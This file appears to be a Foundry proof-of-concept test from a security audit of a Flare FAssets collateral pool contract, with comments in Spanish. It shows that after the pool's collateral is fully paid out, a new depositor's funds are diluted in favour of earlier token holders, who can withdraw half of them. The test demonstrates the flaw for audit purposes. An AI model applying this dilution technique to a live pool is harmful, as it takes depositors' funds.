// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

import {Test} from "forge-std/Test.sol";
import {CollateralPool} from "../../contracts/collateralPool/implementation/CollateralPool.sol";
import {CollateralPoolToken} from "../../contracts/collateralPool/implementation/CollateralPoolToken.sol";
import {FAsset} from "../../contracts/fassetToken/implementation/FAsset.sol";
import {FAssetProxy} from "../../contracts/fassetToken/implementation/FAssetProxy.sol";
import {AssetManagerMock} from "../../contracts/assetManager/mock/AssetManagerMock.sol";
import {WNatMock} from "../../contracts/flareSmartContracts/mock/WNatMock.sol";

// L-01: si payout() deja totalCollateral == 0 con tokens aun emitidos (p. ej. default de redencion que paga
// maxRedemptionCollateral = todo el pool), enter() acuna 1:1 (_collateralToTokenShare) y el nuevo depositante
// (tipicamente el agente que recompra tokens para reponer el CR del pool) comparte su deposito con los
// tenedores viejos, cuyos tokens no valian nada.
contract PoC_L01_EnterDrainedPool is Test {
    CollateralPool pool;
    CollateralPoolToken token;
    FAsset fAsset;
    AssetManagerMock am;
    WNatMock wNat;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        wNat = new WNatMock(makeAddr("governance"), "wNative", "wNat");
        am = new AssetManagerMock(wNat);
        FAsset impl = new FAsset();
        fAsset = FAsset(address(new FAssetProxy(address(impl), "fXRP", "FXRP", "XRP", "XRP", 6)));
        fAsset.setAssetManager(address(am));
        pool = new CollateralPool(makeAddr("agentVault"), address(am), address(fAsset), 12000);
        token = new CollateralPoolToken(address(pool), "FCPT", "FCPT");
        vm.prank(address(am));
        pool.setPoolToken(address(token));
        am.registerFAssetForCollateralPool(fAsset);
        am.setCheckForValidAgentVaultAddress(false);
        am.setFAssetsBackedByPool(0);
    }

    function test_newDepositorDilutedWhenPoolDrained() public {
        vm.deal(alice, 100 ether);
        vm.prank(alice);
        pool.enter{value: 100 ether}();
        // el asset manager paga todo el colateral del pool (default / liquidacion)
        vm.prank(address(am));
        pool.payout(makeAddr("redeemer"), 100 ether, 0);
        assertEq(pool.totalCollateral(), 0);
        assertEq(token.totalSupply(), 100 ether, "los tokens de alice siguen vivos");

        // bob (o el agente reponiendo el pool) entra con 100 NAT y recibe 100 tokens (1:1)
        vm.deal(bob, 100 ether);
        vm.prank(bob);
        pool.enter{value: 100 ether}();
        assertEq(token.balanceOf(bob), 100 ether);

        // alice sale con la mitad del deposito de bob
        uint256 before = alice.balance;
        vm.prank(alice);
        pool.exit(100 ether);
        assertEq(alice.balance - before, 50 ether, "alice se lleva 50 NAT de bob");
        assertEq(pool.totalCollateral(), 50 ether, "a bob le quedan 50 de sus 100");
    }
}
